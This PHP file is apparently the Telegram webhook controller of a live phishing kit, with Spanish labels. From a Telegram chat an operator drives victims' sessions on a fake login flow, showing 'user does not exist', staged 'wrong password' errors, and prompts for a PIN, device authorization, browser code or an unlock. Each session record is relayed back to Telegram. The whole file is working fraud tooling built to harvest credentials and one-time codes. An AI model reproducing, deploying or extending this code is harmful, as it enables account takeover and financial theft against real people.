<?php
require_once __DIR__ . '/config.php';

$raw = file_get_contents('php://input');
$update = json_decode((string)$raw, true);
if (!is_array($update) || empty($update['callback_query'])) {
    http_response_code(200);
    echo 'OK';
    exit;
}

$cq = $update['callback_query'];
$cqId = (string)($cq['id'] ?? '');
$data = (string)($cq['data'] ?? '');
$chatId = (string)($cq['message']['chat']['id'] ?? CHAT_ID);
$msgId = $cq['message']['message_id'] ?? null;

$partes = explode('|', $data);
if (count($partes) !== 3 || $partes[0] !== 'act') {
    telegramRequest('answerCallbackQuery', ['callback_query_id' => $cqId]);
    exit;
}

$accion = $partes[1];
$sid = limpiarId($partes[2]);

$sesiones = cargarSesiones();
if ($sid === '' || !isset($sesiones[$sid]) || !is_array($sesiones[$sid])) {
    telegramRequest('answerCallbackQuery', [
        'callback_query_id' => $cqId,
        'text' => 'Sesión no encontrada',
        'show_alert' => false,
    ]);
    exit;
}

$s =& $sesiones[$sid];
$s['chat_id'] = $chatId;
if ($msgId) {
    $s['message_id'] = $msgId;
}
$s['error'] = false;
$s['ultima_conexion_telegram'] = estaEnLinea($s);
$aviso = 'Actualizado';

switch ($accion) {
    case 'no_existe':
        $s['estado'] = 'usuario_no_existe';
        $s['destino'] = 'login_no_existe';
        $s['error'] = true;
        $aviso = 'Enviado: Usuario no existe';
        break;

    case 'pass_err':
        $intentos = ((int)($s['intentos_pass_err'] ?? 0)) + 1;
        $s['intentos_pass_err'] = $intentos;

        if ($intentos >= 3) {
            $s['estado'] = 'usuario_bloqueado';
            $s['destino'] = 'bloqueado';
            $s['error'] = true;
            $aviso = '3 intentos alcanzados: Usuario bloqueado';
        } else {
            $s['estado'] = 'pass_incorrecta';
            $s['destino'] = 'login_pass_err';
            $s['error'] = true;
            $aviso = "Contraseña incorrecta ({$intentos}/3)";
        }
        break;

    case 'pin':
        $s['estado'] = 'pedir_pin';
        $s['destino'] = 'pin';
        $aviso = 'Solicitado: Pedir PIN';
        break;

    case 'pin_err':
        $s['estado'] = 'pin_incorrecto';
        $s['destino'] = 'pin_err';
        $s['error'] = true;
        $aviso = 'Enviado: PIN incorrecto';
        break;

    case 'dev_ok':
        $s['estado'] = 'dispositivo_autorizado';
        $s['destino'] = 'dispositivo_ok';
        $aviso = 'Enviado: Autorizar dispositivo';
        break;

    case 'dev_err':
        $s['estado'] = 'dispositivo_no_autorizado';
        $s['destino'] = 'dispositivo_err';
        $s['error'] = true;
        $aviso = 'Enviado: Dispositivo no autorizado';
        break;

    case 'nav_code':
        $s['estado'] = 'codigo_navegador';
        $s['destino'] = 'navegador';
        $aviso = 'Solicitado: Código navegador';
        break;

    case 'arroba':
        $s['estado'] = 'pedir_arroba';
        $s['destino'] = 'arroba';
        $aviso = 'Solicitado: @';
        break;

    case 'desbloquear':
        $s['estado'] = 'pedir_desbloquear';
        $s['destino'] = 'desbloquear';
        $aviso = 'Solicitado: Desbloquear';
        break;
}

reenviarTarjetaTelegram($sid, $s);
guardarSesiones($sesiones);

telegramRequest('answerCallbackQuery', [
    'callback_query_id' => $cqId,
    'text' => $aviso,
    'show_alert' => false,
]);

echo 'OK';
